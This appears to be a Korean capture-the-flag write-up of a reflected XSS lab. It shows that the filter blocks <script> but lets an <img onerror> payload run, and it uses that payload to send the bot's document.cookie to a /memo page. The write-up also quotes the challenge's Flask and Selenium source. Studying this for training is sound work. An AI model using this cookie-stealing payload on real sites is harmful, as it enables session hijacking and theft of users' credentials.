`POC`



`/vuln?param=' ' 경로 취약점`



<script></script>는 필터링되고

<img width="1106" height="171" alt="script필터링" src="https://github.com/user-attachments/assets/1fd868ce-8e36-4ecb-984f-0cb4da81ac98" />




문자열은 출력된다

<img width="1028" height="180" alt="문자열출력" src="https://github.com/user-attachments/assets/4c62c639-ea81-48f2-9b7d-79438f66e155" />




<img>의 onerror 옵션이 작동됨을 확인

<img width="1557" height="246" alt="onerror실행" src="https://github.com/user-attachments/assets/9f39333a-9013-4a32-a8f2-0bc49bf1dc39" />







`/memo?memo="문자열" 문자열이 메모된다.`

<img width="1766" height="189" alt="memo경로" src="https://github.com/user-attachments/assets/5b7adc30-c8c0-42bf-a708-4998d70b1c86" />








`/flag`


<img width="1333" height="200" alt="flag" src="https://github.com/user-attachments/assets/64f9c122-76ed-4534-93fb-c88536bde3be" />







`익스플로잇`


/flag 폼 입력란에 `<img src="X" onerror="location.href='/memo?memo=' + document.cookie" >` 입력시


```python
@app.route("/flag", methods=["GET", "POST"])
def flag():
    if request.method == "GET":
        return render_template("flag.html")
    elif request.method == "POST":
        param = request.form.get("param")
        if not check_xss(param, {"name": "flag", "value": FLAG.strip()}):
            return '<script>alert("wrong??");history.go(-1);</script>'

        return '<script>alert("good");history.go(-1);</script>'

def check_xss(param, cookie={"name": "name", "value": "value"}):
    url = f"http://127.0.0.1:8000/vuln?param={urllib.parse.quote(param)}"
    return read_url(url, cookie)
```


check_xss함수가 `http://127.0.0.1:8000/vuln?param=<img src="X" onerror="location.href='/memo?memo=' + document.cookie" >` url을 만들게되고



```python
def read_url(url, cookie={"name": "name", "value": "value"}):
    cookie.update({"domain": "127.0.0.1"})
    try:
        service = Service(executable_path="/chromedriver")
        options = webdriver.ChromeOptions()
        for _ in [
            "headless",
            "window-size=1920x1080",
            "disable-gpu",
            "no-sandbox",
            "disable-dev-shm-usage",
        ]:
            options.add_argument(_)
        driver = webdriver.Chrome(service=service, options=options)
        driver.implicitly_wait(3)
        driver.set_page_load_timeout(3)
        driver.get("http://127.0.0.1:8000/")
        driver.add_cookie(cookie)
        driver.get(url)
    except Exception as e:
        driver.quit()
        # return str(e)
        return False
    driver.quit()
    return True
```

사용자가 악성링크를 클릭하여 자신의 쿠키정보를 /memo에 메모하게 된다.

